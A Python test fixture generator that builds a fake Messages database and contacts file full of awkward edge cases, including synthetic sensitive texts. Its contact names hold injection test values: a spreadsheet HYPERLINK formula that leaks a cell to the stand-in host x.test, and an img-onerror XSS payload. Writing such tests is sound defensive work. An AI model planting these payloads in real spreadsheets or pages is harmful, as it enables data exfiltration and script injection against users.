"""Builds a small fake Messages database full of awkward cases, for tests only: two people with one name, two phones with
the same last ten digits, unsent texts, impossible dates, private things in texts, and hundreds of chats.
Usage: python3 test/make_odd.py OUTDIR"""
import os, sqlite3, sys, time
out = sys.argv[1]; os.makedirs(out, exist_ok=True); path = os.path.join(out, 'odd.db')
if os.path.exists(path): sys.exit('There is already an odd.db in that folder.')
db = sqlite3.connect(path); c = db.cursor()
c.executescript("""
CREATE TABLE handle (ROWID INTEGER PRIMARY KEY AUTOINCREMENT UNIQUE, id TEXT NOT NULL, service TEXT NOT NULL, UNIQUE (id, service));
CREATE TABLE chat (ROWID INTEGER PRIMARY KEY AUTOINCREMENT, guid TEXT UNIQUE NOT NULL, style INTEGER, chat_identifier TEXT, display_name TEXT);
CREATE TABLE message (ROWID INTEGER PRIMARY KEY AUTOINCREMENT, guid TEXT UNIQUE NOT NULL, text TEXT, handle_id INTEGER DEFAULT 0, attributedBody BLOB, date, is_from_me INTEGER DEFAULT 0, item_type INTEGER DEFAULT 0,
  cache_has_attachments INTEGER DEFAULT 0, associated_message_guid TEXT, associated_message_type INTEGER DEFAULT 0, thread_originator_guid TEXT, date_retracted INTEGER DEFAULT 0);
CREATE TABLE chat_message_join (chat_id INTEGER, message_id INTEGER, message_date INTEGER DEFAULT 0, PRIMARY KEY (chat_id, message_id));
CREATE TABLE chat_handle_join (chat_id INTEGER, handle_id INTEGER, UNIQUE(chat_id, handle_id));
""")
NOW = (time.time() - 978307200) * 1e9; DAY = 86400e9; ids = {}; n = 0
def who(h):
    if h not in ids: c.execute("INSERT INTO handle(id,service) VALUES(?,'iMessage')", (h,)); ids[h] = c.lastrowid
    return ids[h]
def chat(title, *people):
    c.execute("INSERT INTO chat(guid,style,chat_identifier,display_name) VALUES(?,?,?,?)", (f'c{title}{people[0]}', 43 if len(people) > 1 or title else 45, people[0], title)); at = c.lastrowid
    for p in people: c.execute("INSERT INTO chat_handle_join VALUES(?,?)", (at, who(p)))
    return at
def text(at, h, s, date=None, unsent=0):
    global n; n += 1; d = NOW - 30 * DAY + n * 60e9 if date is None else date
    c.execute("INSERT INTO message(guid,text,handle_id,is_from_me,date,date_retracted) VALUES(?,?,?,?,?,?)", (f'm{n}', s, who(h) if h else 0, 0 if h else 1, d, unsent)); m = c.lastrowid
    c.execute("INSERT INTO chat_message_join VALUES(?,?,?)", (at, m, d if isinstance(d, (int, float)) else 0))
MOM, STRANGER, ALEX, ALEX2, SAM = '+19175550101', '+919175550101', '+14155550201', '+14155550202', '+14155550203'
g = chat('Same Name', ALEX, ALEX2, SAM)
for i in range(30): text(g, ALEX, 'one here'); text(g, ALEX2, 'two here'); text(g, SAM, 'three here')
for h in (ALEX, ALEX2):
    d = chat('', h)
    for i in range(15): text(d, h, 'just us')
g = chat('Same Digits', MOM, STRANGER, SAM)
for i in range(30): text(g, MOM, 'dinner is ready'); text(g, STRANGER, "STRANGER can't make it anymore"); text(g, SAM, 'ok')
# One private thing per text. Every line also reads like someone backing out, which is what makes a text worth quoting.
g = chat('Private', ALEX, SAM); BAIL = "can't make it anymore "
for s in ['join zoom.us/j/93?pwd=SeCrEtTok', 'write to josé@example.com', 'call 415–555–01–99', 'call 4 1 5 5 5 5 0 1 9 9', 'i want to kill myself', 'my hiv test is at 6', 'the door code is 88', "i'm at 12 Oak Street", 'www.example.com has it', '她的外婆去世了', 'mi abuela se murió esta mañana']: text(g, ALEX, BAIL + s if s.isascii() or '@' in s or '–' in s else s)
text(g, ALEX, 'UNSENTWORDS ' + BAIL, unsent=int(NOW))
for i in range(12): text(g, SAM, BAIL + 'FINETOQUOTE')
for i in range(40): text(g, ALEX, 'ok nice'); text(g, SAM, 'ok nice')
g = chat('Bad Dates', ALEX, SAM)
for d in (0, -5, 9e18, 'last tuesday', None): text(g, ALEX, 'when was this', d if d is not None else 'x')
for i in range(20): text(g, SAM, 'normal date')
g = chat('Two Hundred', *[f'+1415556{i:04d}' for i in range(200)])
for i in range(400): text(g, f'+1415556{i % 200:04d}', 'hello all')
# Names that try to be spreadsheet formulas or web code, and people the texts mention who aren't in the contacts.
TRICKY = ['"=HYPERLINK("http://x.test/?q="&B2,"Priya")', ' =1+1', '\u200b@SUM(A1)', '-2+3', '<img src=x onerror=alert(1)>', '__proto__']; TEL = [f'+1415558{i:04d}' for i in range(len(TRICKY))]
g = chat('Tricky', *TEL)
for i in range(240): text(g, TEL[i % 6], ['love taylor so much', "jordan and taylor's late", 'dinner with jordan', 'summer dinner'][i % 4])
# More chats than the list shows. The last ones are groups with people who are in no other chat.
for i in range(1560):
    h = f'+1415557{i:04d}'; at = chat('' if i < 1540 else f'Quiet {i}', *([h] if i < 1540 else [h, SAM])); text(at, h, 'hey')
db.commit(); db.close()
card = lambda name, *tel: 'BEGIN:VCARD\nVERSION:3.0\nFN:' + name + '\n' + ''.join('TEL:' + t + '\n' for t in tel) + 'END:VCARD\n'
open(os.path.join(out, 'odd.vcf'), 'w').write(card('Alex', ALEX) + card('Alex', ALEX2) + card('415-555-0203', SAM) + card('Mom', '+1 (917) 555-0101') + ''.join(card(f'Neighbor {i}', f'(415) 556-{i:04d}') for i in range(200)) + ''.join(card(n, t) for n, t in zip(TRICKY, TEL)) + card('Quietest Person', '+14155571559'))
print('odd', n)
